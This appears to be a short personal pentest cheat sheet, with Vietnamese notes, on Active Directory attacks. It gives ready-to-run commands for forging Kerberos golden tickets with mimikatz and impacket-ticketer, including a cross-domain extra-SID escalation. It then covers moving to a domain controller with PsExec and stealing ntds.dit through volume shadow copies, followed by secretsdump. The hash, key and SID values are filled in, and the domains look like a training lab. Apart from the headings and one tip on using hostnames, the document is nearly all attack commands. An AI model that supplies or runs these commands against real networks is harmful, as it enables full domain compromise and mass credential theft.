- **Golden ticket**
    
    - [ ] `privilege::debug`  
        `lsadump::lsa /patch`  
        `Trích xuất hash krbtgt`
    - [ ] `kerberos::purge`
    - [ ] `kerberos::golden /user:jen /domain:corp.com /sid:S-1-5-21-1987370270-658905905-1781884369 /krbtgt:1693c6cefafffc7af11ef34d1c788f47 /ptt`
    - [ ] `misc::cmd`
    - [ ]
    - [ ] `PsExec.exe \\dc1 cmd.exe`
    - [ ]
    - [ ] `impacket-ticketer -aesKey b2304e451b53dc5e71c08ddd0fd06a3803d8f14243020fd46c80ad44ec75d2a2 -domain sub.poseidon.yzx -domain-sid S-1-5-21-4168247447-1722543658-2110108262 -extra-sid S-1-5-21-1190331060-1711709193-932631991-519 -extra-pac administrator`
    
    ```jsx
    impacket-ticketer -aesKey <AES_KEY> -domain <DOMAIN_FQDN> -domain-sid <DOMAIN_SID> -extra-sid <EXTRA_SID> -extra-pac <PAC_OPTION> <USERNAME>
    ```
    
    - [ ] `export KRB5CCNAME=$PWD/administrator.ccache`
    - [ ] `impacket-psexec 'sub.poseidon.yzx/administrator@dc01.poseidon.yzx' -k -no-pass`
    
    **Lưu ý quan trọng về xác thực mạng**
    
    - **Bắt buộc dùng Hostname (`\\dc1`):** Để hệ thống nhận diện và gửi vé Kerberos TGT đã nạp trong bộ nhớ.
    - **Không dùng địa chỉ IP (`\\192.168.50.70`):** Windows sẽ tự động hạ cấp (fallback) sang xác thực **NTLM**, khiến yêu cầu bị từ chối quyền (_Access is denied_).
- **Shadow copies**
    
    - [ ] `vshadow.exe -nw -p C:`
    - [ ] `copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy2\windows\ntds\ntds.dit C:\ntds.dit.bak`
    - [ ] `reg.exe save hklm\system c:\system.bak`
    - [ ]
    - [ ] `impacket-secretsdump -ntds ntds.dit.bak -system system.bak LOCAL`